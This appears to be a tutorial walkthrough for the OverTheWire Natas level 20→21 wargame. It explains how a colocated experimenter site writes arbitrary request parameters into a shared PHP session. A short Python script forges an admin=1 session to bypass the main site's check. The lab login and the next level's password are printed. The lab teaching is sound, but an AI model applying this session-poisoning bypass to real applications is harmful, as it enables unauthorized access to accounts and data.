---
title: "OverTheWire Natas — Level 20 → 21"
description: "A step by step tutorial for OverTheWire Natas Level 20 → 21."
pubDate: "2024-04-09"
slug: "overTheWire-Natas-Level-20-to-21"
category: "Web"
series: "natas"
seriesOrder: 21
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "cookies-sessions", "auth-bypass"]
officialUrl: "https://overthewire.org/wargames/natas/natas21.html"
comments: true
readingTime: 2
---

## Login

URL: [http://natas21.natas.labs.overthewire.org](http://natas21.natas.labs.overthewire.org)  
Credentials: **natas21:BPhv63cKE1lkQl04cE5CuFTzXe15NfiH**

```bash
# Using curl (optional):
curl -u natas21:BPhv63cKE1lkQl04cE5CuFTzXe15NfiH 
  http://natas21.natas.labs.overthewire.org/
````

![homepage](/assets/images/natas/level-20-to-21/homepage.jpg)

---

## Task

This level has **two colocated sites**:

1. **Main site** (`natas21.natas.labs.overthewire.org`)
   → checks if your session has `admin=1` to show the password.

2. **Experimenter site** (`natas21-experimenter.natas.labs.overthewire.org`)
   → lets you write arbitrary session keys into the same session storage.

We’ll exploit the experimenter to insert `admin=1` into the session, then reuse that cookie on the main site.

---

## A little bit of Theory

From the experimenter source:

```php
if(array_key_exists("submit", $_REQUEST)) {
    foreach($_REQUEST as $key => $val) {
        $_SESSION[$key] = $val;
    }
}
```

⚠️ Any key/value pair we pass is written to the session.
If we send `admin=1`, our session now has the correct flag.

Meanwhile, the main site checks:

```php
if ($_SESSION and array_key_exists("admin", $_SESSION) and $_SESSION["admin"] == 1) {
   // print credentials
}
```

So the trick is:
**Forge a session with `admin=1` on the experimenter → reuse it on the main site.**

---

## Solution

Instead of Burp, let’s automate with Python 🚀:

```python
import requests

URL_MAIN = "http://natas21.natas.labs.overthewire.org/"
URL_EXP = "http://natas21-experimenter.natas.labs.overthewire.org/"
AUTH = ("natas21", "BPhv63cKE1lkQl04cE5CuFTzXe15NfiH")

# Start a session so cookies persist
s = requests.Session()
s.auth = AUTH

# Step 1: Forge admin session on the experimenter page
s.get(URL_EXP, params={"submit": "", "admin": "1"})

# Step 2: Reuse the same cookie on the main site
r = s.get(URL_MAIN)
print(r.text)
```

Running this script prints the HTML response from the main site — including the credentials for the next level 🎉.

![python-output](/assets/images/natas/level-20-to-21/python-output.jpg)

---

## Password

```
d8rwGBl0Xslg3b76uh3fEbSlnOUBlozz
```

---

## Troubleshooting

* Still a regular user? → Ensure you call the **experimenter** with `?submit&admin=1` before requesting the main site.
* Session not carried over? → Make sure to use the same `requests.Session()` so cookies persist.
* Expired? → Just rerun the script; it will forge a fresh session.

---

**Nice work 🎉** You chained two colocated apps: one to **set arbitrary session values**, the other to **trust them blindly**. That gave you the credentials for **natas22**.

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

